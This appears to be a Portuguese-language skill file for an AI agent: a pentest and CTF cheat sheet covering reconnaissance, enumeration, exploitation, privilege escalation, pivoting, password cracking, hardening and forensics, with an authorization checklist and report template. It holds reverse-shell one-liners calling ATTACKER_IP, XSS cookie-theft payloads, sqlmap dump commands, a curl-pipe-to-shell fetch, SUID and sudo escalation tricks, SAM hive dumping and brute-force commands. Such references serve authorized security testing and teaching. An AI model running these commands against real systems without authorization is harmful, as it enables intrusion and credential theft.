---
name: Cybersecurity
description: >
  Segurança ofensiva e defensiva. Reconhecimento (nmap, subfinder, OSINT),
  enumeração de serviços, análise de vulnerabilidades, exploração básica,
  hardening de sistemas (Linux/Windows), análise de tráfego (Wireshark/tcpdump),
  forense básico, CTF solving, password cracking, privilege escalation,
  reverse shells, pivoting. Complementa app-sec (código) com segurança de
  infra, rede e sistemas. Use para pentesting, CTFs, hardening, investigação
  de incidentes, análise de malware, OSINT. Triggers: pentest, nmap, exploit,
  vulnerabilidade, CVE, hardening, firewall, reverse shell, privilege escalation,
  CTF, forense, OSINT, brute force, password crack, wireshark, metasploit,
  burp suite, gobuster, sqlmap, hydra, john, hashcat.
metadata:
  author: ghost
  category: security
  version: "1.0.0"
  tags: security,pentest,offensive,defensive,ctf,osint,hardening,forensics
---

# Cybersecurity — Ofensivo & Defensivo

Segurança prática. Menos teoria, mais terminal.

---

## Metodologia de Pentest (5 fases)

```
1. RECON         → Mapear superfície de ataque (passivo + ativo)
2. ENUMERATE     → Identificar serviços, versões, usuários, shares
3. EXPLOIT       → Explorar vulnerabilidades encontradas
4. POST-EXPLOIT  → Escalar privilégios, pivotar, persistir
5. REPORT        → Documentar findings com evidências e remediação
```

---

## Fase 1 — Reconhecimento

### Passivo (sem tocar no alvo)

```bash
# OSINT — coletar info pública
whois example.com
dig example.com ANY
dig +short example.com MX TXT NS

# Subdomínios
subfinder -d example.com -silent
amass enum -passive -d example.com
# Google dorks
# site:example.com filetype:pdf
# site:example.com inurl:admin
# site:example.com intitle:"index of"

# Emails e credenciais vazadas
theHarvester -d example.com -b google,bing,linkedin

# Tecnologias (headers, frameworks)
whatweb https://example.com
curl -sI https://example.com | grep -iE "server|x-powered|x-frame|x-xss|content-security"

# Wayback Machine — páginas antigas
waybackurls example.com | sort -u

# Certificados (descobrir subdomínios)
curl -s "https://crt.sh/?q=%25.example.com&output=json" | jq -r '.[].name_value' | sort -u
```

### Ativo (toca no alvo — precisa de permissão)

```bash
# Port scan — top 1000
nmap -sV -sC -oN scan.txt TARGET

# Scan completo (todas as portas)
nmap -p- -sV --min-rate 5000 -oN full-scan.txt TARGET

# UDP scan (top 20 — UDP é lento)
nmap -sU --top-ports 20 -sV TARGET

# Scan de vulnerabilidades
nmap --script vuln TARGET

# Service version fingerprint agressivo
nmap -sV --version-intensity 5 -A TARGET
```

### Cheatsheet nmap

| Flag | O que faz |
|------|-----------|
| `-sV` | Detecta versão do serviço |
| `-sC` | Scripts padrão (equivale a `--script=default`) |
| `-sS` | SYN scan (stealth, precisa root) |
| `-sU` | UDP scan |
| `-p-` | Todas as 65535 portas |
| `-A` | OS detection + version + scripts + traceroute |
| `-oN` | Output normal (arquivo) |
| `-oX` | Output XML (pra parsear) |
| `--min-rate 5000` | Mínimo 5000 pacotes/s (rápido) |
| `--script vuln` | Scripts de vulnerabilidade |
| `-Pn` | Skip host discovery (assume up) |

---

## Fase 2 — Enumeração

### Web (80/443)

```bash
# Directory bruteforce
gobuster dir -u http://TARGET -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt,bak
feroxbuster -u http://TARGET -w wordlist.txt -x php,html -t 50

# Nikto — scanner de vuln web
nikto -h http://TARGET

# Subdomain bruteforce
ffuf -u http://FUZZ.example.com -w subdomains.txt -mc 200,301,302

# Virtual host discovery
ffuf -u http://TARGET -H "Host: FUZZ.example.com" -w wordlist.txt -fs 0

# WAF detection
wafw00f http://TARGET

# API fuzzing
ffuf -u http://TARGET/api/FUZZ -w api-endpoints.txt -mc 200,201,401,403
```

### SMB (445)

```bash
# Enumerar shares sem credencial
smbclient -L //TARGET -N
smbmap -H TARGET
crackmapexec smb TARGET --shares

# Enumerar users
enum4linux -a TARGET
crackmapexec smb TARGET --users

# Acessar share
smbclient //TARGET/sharename -U username
```

### DNS (53)

```bash
# Zone transfer (se permitido — raro mas vale tentar)
dig axfr @TARGET example.com

# Brute force de subdomínios via DNS
dnsenum example.com
```

### LDAP (389/636)

```bash
# Enumerar sem credencial
ldapsearch -x -H ldap://TARGET -b "dc=example,dc=com"
# Com credencial
ldapsearch -x -H ldap://TARGET -D "user@example.com" -w 'password' -b "dc=example,dc=com"
```

### SNMP (161/UDP)

```bash
# Community strings default
onesixtyone TARGET -c /usr/share/seclists/Discovery/SNMP/common-community-strings.txt
snmpwalk -c public -v2c TARGET
```

### SSH (22)

```bash
# Banner grab
nc -nv TARGET 22

# Brute force (COM PERMISSÃO)
hydra -l admin -P wordlist.txt ssh://TARGET -t 4
```

---

## Fase 3 — Exploração

### SQL Injection

```bash
# Automático
sqlmap -u "http://TARGET/page?id=1" --dbs --batch
sqlmap -u "http://TARGET/page?id=1" -D dbname --tables --batch
sqlmap -u "http://TARGET/page?id=1" -D dbname -T users --dump --batch

# Com cookie/header de auth
sqlmap -u "http://TARGET/api/search?q=test" --cookie="session=abc123" --batch

# POST request
sqlmap -u "http://TARGET/login" --data="user=admin&pass=test" --batch
```

### XSS

```bash
# Payloads comuns pra testar
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
"><script>alert(document.cookie)</script>
javascript:alert(1)

# DOM XSS — checar se input aparece em:
# innerHTML, document.write, eval, location.href, src=
```

### Reverse Shells

```bash
# Bash
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1

# Python
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("ATTACKER_IP",4444));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/bash")'

# Netcat
nc -e /bin/bash ATTACKER_IP 4444
# Sem -e (OpenBSD nc)
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc ATTACKER_IP 4444 >/tmp/f

# PowerShell
powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('ATTACKER_IP',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length))-ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$s.Write(([text.encoding]::ASCII.GetBytes($r)),0,$r.Length)}"

# Listener
nc -lvnp 4444
# ou com rlwrap pra history
rlwrap nc -lvnp 4444
```

### Upgrade de shell

```bash
# Passo 1: spawn PTY
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Passo 2: Ctrl+Z (background)
# Passo 3: no host
stty raw -echo && fg
# Passo 4: na shell
export TERM=xterm
```

---

## Fase 4 — Pós-Exploração

### Linux Privilege Escalation

```bash
# Checklist rápido
whoami && id
sudo -l                          # O que posso rodar como sudo?
find / -perm -4000 2>/dev/null   # SUID binaries
find / -writable -type f 2>/dev/null  # Arquivos graváveis
cat /etc/crontab                 # Cron jobs
ls -la /etc/cron*                # Cron directories
env                              # Variáveis de ambiente
cat /etc/passwd                  # Usuários
cat /etc/shadow 2>/dev/null      # Hashes (precisa root)
uname -a                         # Kernel version → searchsploit
ps aux                           # Processos rodando
ss -tlnp                         # Portas abertas
find / -name "*.conf" -o -name "*.bak" -o -name "*.old" 2>/dev/null  # Config files

# Ferramentas automáticas
# linPEAS
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh

# Linux exploit suggester
./linux-exploit-suggester.sh
```

#### SUID Exploitation

```bash
# Encontrar SUID
find / -perm -4000 -type f 2>/dev/null

# Checar no GTFOBins: https://gtfobins.github.io/
# Exemplos comuns:
# find com SUID
find . -exec /bin/bash -p \;
# python com SUID
python3 -c 'import os;os.setuid(0);os.system("/bin/bash")'
# vim com SUID
vim -c ':!bash'
```

#### Sudo Exploitation

```bash
# sudo -l mostra "(ALL) NOPASSWD: /usr/bin/vim"
sudo vim -c ':!bash'

# sudo -l mostra "(ALL) NOPASSWD: /usr/bin/env"
sudo env /bin/bash

# sudo -l mostra "(ALL) NOPASSWD: /usr/bin/awk"
sudo awk 'BEGIN {system("/bin/bash")}'
```

### Windows Privilege Escalation

```powershell
# Info básica
whoami /all
systeminfo
net user
net localgroup Administrators
ipconfig /all

# Serviços vulneráveis
wmic service get name,pathname,startmode | findstr /i "auto" | findstr /v "C:\Windows"
# Unquoted service paths → hijack

# AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

# Stored credentials
cmdkey /list
# Se tiver credenciais salvas:
runas /savecred /user:admin cmd.exe

# SAM/SYSTEM (se acessível)
reg save HKLM\SAM sam.bak
reg save HKLM\SYSTEM system.bak
# Extrair hashes offline com secretsdump.py

# winPEAS
.\winPEASx64.exe
```

### Pivoting

```bash
# SSH tunnel — acessar rede interna via máquina comprometida
# Local port forward: acessar serviço interno na porta 8080
ssh -L 8080:INTERNAL_IP:80 user@COMPROMISED_HOST

# Dynamic SOCKS proxy
ssh -D 9050 user@COMPROMISED_HOST
# Usar com proxychains
proxychains nmap -sT INTERNAL_IP

# Chisel (sem SSH)
# No attacker:
chisel server --reverse --port 8888
# Na vítima:
chisel client ATTACKER_IP:8888 R:socks
```

---

## Password Cracking

### Hashcat

```bash
# Identificar tipo de hash
hashid 'HASH_AQUI'
# ou: https://hashes.com/en/tools/hash_identifier

# MD5
hashcat -m 0 hashes.txt wordlist.txt

# SHA256
hashcat -m 1400 hashes.txt wordlist.txt

# NTLM (Windows)
hashcat -m 1000 hashes.txt wordlist.txt

# bcrypt
hashcat -m 3200 hashes.txt wordlist.txt

# Com regras (muta a wordlist)
hashcat -m 0 hashes.txt wordlist.txt -r /usr/share/hashcat/rules/best64.rule

# Mask attack (brute force com padrão)
hashcat -m 0 hashes.txt -a 3 ?u?l?l?l?d?d?d?d  # Ex: Pass1234
```

### John the Ripper

```bash
# Auto-detect hash type
john hashes.txt --wordlist=wordlist.txt

# Formato específico
john --format=raw-md5 hashes.txt --wordlist=wordlist.txt

# Mostrar senhas crackeadas
john --show hashes.txt

# ZIP/RAR protegido
zip2john protected.zip > hash.txt
john hash.txt --wordlist=wordlist.txt
```

### Hydra (brute force online)

```bash
# SSH
hydra -l admin -P wordlist.txt ssh://TARGET -t 4

# HTTP POST form
hydra -l admin -P wordlist.txt TARGET http-post-form "/login:user=^USER^&pass=^PASS^:Invalid"

# FTP
hydra -l admin -P wordlist.txt ftp://TARGET

# RDP
hydra -l admin -P wordlist.txt rdp://TARGET
```

---

## Análise de Tráfego

### tcpdump

```bash
# Capturar tráfego
tcpdump -i eth0 -w capture.pcap

# Filtros
tcpdump -i eth0 host TARGET
tcpdump -i eth0 port 80
tcpdump -i eth0 'tcp and port 443'

# Ler pcap
tcpdump -r capture.pcap -A  # ASCII
tcpdump -r capture.pcap -X  # Hex + ASCII
```

### Wireshark (filtros úteis)

```
# HTTP
http.request.method == "POST"
http.response.code == 200
http contains "password"

# DNS
dns.qry.name contains "example"

# TCP
tcp.port == 4444
tcp.flags.syn == 1 && tcp.flags.ack == 0   # SYN scan detection

# Credenciais em texto claro
ftp || telnet || http.authbasic

# Follow TCP stream: botão direito → Follow → TCP Stream
```

---

## Hardening

### Linux

```bash
# Updates
apt update && apt upgrade -y

# SSH hardening (/etc/ssh/sshd_config)
PermitRootLogin no
PasswordAuthentication no        # só chave
MaxAuthTries 3
AllowUsers deploy admin

# Firewall (ufw)
ufw default deny incoming
ufw default allow outgoing
ufw allow 22/tcp                 # SSH
ufw allow 80/tcp                 # HTTP
ufw allow 443/tcp                # HTTPS
ufw enable

# Fail2ban
apt install fail2ban
# /etc/fail2ban/jail.local
# [sshd]
# enabled = true
# maxretry = 3
# bantime = 3600

# Audit — verificar SUID
find / -perm -4000 -exec ls -la {} \; 2>/dev/null

# Cron — verificar jobs suspeitos
crontab -l
ls -la /etc/cron*

# Remover serviços desnecessários
systemctl list-unit-files --type=service --state=enabled
systemctl disable <serviço>
```

### Windows

```powershell
# Windows Defender
Set-MpPreference -DisableRealtimeMonitoring $false
Update-MpSignature

# Firewall
Set-NetFirewallProfile -Profile Domain,Public,Private -Enabled True

# Audit policy
auditpol /set /category:"Logon/Logoff" /success:enable /failure:enable

# Desabilitar SMBv1
Disable-WindowsOptionalFeature -Online -FeatureName SMB1Protocol

# Verificar portas abertas
netstat -ano | findstr LISTENING
```

---

## Forense Básico

```bash
# Metadata de arquivos
exiftool arquivo.jpg
strings suspicious_binary | head -50

# Análise de binário
file suspicious_file
xxd suspicious_file | head -20
binwalk suspicious_file            # Arquivos embutidos

# Volatility (memory forensics)
volatility -f memory.dump imageinfo
volatility -f memory.dump --profile=Win7SP1x64 pslist
volatility -f memory.dump --profile=Win7SP1x64 filescan | grep -i password

# Log analysis
grep -i "failed\|error\|denied\|unauthorized" /var/log/auth.log
journalctl -u sshd --since "1 hour ago"
# Windows
Get-EventLog -LogName Security -InstanceId 4625 -Newest 50  # Failed logins
```

---

## CTF Quick Reference

### Encoding/Decoding

```bash
# Base64
echo -n "texto" | base64
echo "dGV4dG8=" | base64 -d

# Hex
echo -n "texto" | xxd -p
echo "746578746f" | xxd -r -p

# ROT13
echo "texto" | tr 'A-Za-z' 'N-ZA-Mn-za-m'

# URL encode/decode
python3 -c "import urllib.parse; print(urllib.parse.quote('test string'))"
python3 -c "import urllib.parse; print(urllib.parse.unquote('%74%65%73%74'))"
```

### Stego

```bash
# Strings escondidas em imagem
strings image.png | head -30
exiftool image.png
binwalk image.png
steghide extract -sf image.jpg    # Precisa de senha
zsteg image.png                   # PNG/BMP
```

### Crypto

```bash
# Identificar cipher
# - Starts with $6$ → SHA-512 (Linux shadow)
# - Starts with $2b$ → bcrypt
# - 32 hex chars → MD5
# - 40 hex chars → SHA-1
# - 64 hex chars → SHA-256

# CyberChef online: https://gchq.github.io/CyberChef/
```

---

## Wordlists

| Lista | Onde | Uso |
|-------|-----|-----|
| rockyou.txt | `/usr/share/wordlists/rockyou.txt` | Passwords genérico |
| SecLists | github.com/danielmiessler/SecLists | Tudo (dirs, users, passwords, fuzzing) |
| dirbuster | `/usr/share/wordlists/dirbuster/` | Web directories |

```bash
# Gerar wordlist customizada
cewl http://TARGET -d 2 -m 5 -w custom-wordlist.txt

# Mutar wordlist
hashcat --stdout wordlist.txt -r rules/best64.rule > mutated.txt
```

---

## Ferramentas por Categoria

| Categoria | Ferramentas |
|-----------|-------------|
| **Recon** | nmap, subfinder, amass, theHarvester, whatweb, wafw00f |
| **Web** | Burp Suite, gobuster, ffuf, nikto, sqlmap, wfuzz |
| **Password** | hashcat, john, hydra, crackmapexec |
| **Exploit** | Metasploit, searchsploit, pwntools |
| **Post-exploit** | linPEAS, winPEAS, BloodHound, Mimikatz |
| **Pivoting** | chisel, ligolo, SSH tunnels, proxychains |
| **Network** | Wireshark, tcpdump, Responder, Bettercap |
| **Forense** | Volatility, Autopsy, exiftool, binwalk |
| **OSINT** | Maltego, Shodan, theHarvester, recon-ng |
| **CTF** | CyberChef, stegsolve, zsteg, pwntools, RsaCtfTool |

---

## Checklist Pré-Pentest

- [ ] Escopo definido e assinado (regras de engajamento)
- [ ] Autorização por escrito do dono do sistema
- [ ] IPs/domínios dentro do escopo listados
- [ ] Janela de teste definida
- [ ] Contato de emergência do cliente
- [ ] VPN/acesso configurado
- [ ] Ferramentas atualizadas
- [ ] Diretório de trabalho organizado por alvo

## Report Template

```markdown
# Relatório de Pentest

**Cliente:** [nome]
**Escopo:** [IPs, domínios, apps]
**Período:** [data início — data fim]
**Metodologia:** OWASP / PTES / NIST

## Resumo Executivo
[2-3 parágrafos pra C-level — sem jargão técnico]

## Findings

### [CRÍTICO] Título do Finding
- **CVSS:** 9.1
- **CWE:** CWE-89
- **Localização:** http://target/api/search?q=
- **Descrição:** [o que é]
- **Impacto:** [o que um atacante consegue]
- **Evidência:** [screenshot, payload, output]
- **Remediação:** [como corrigir]

## Recomendações (priorizadas)
1. [P1] ...
2. [P2] ...
```
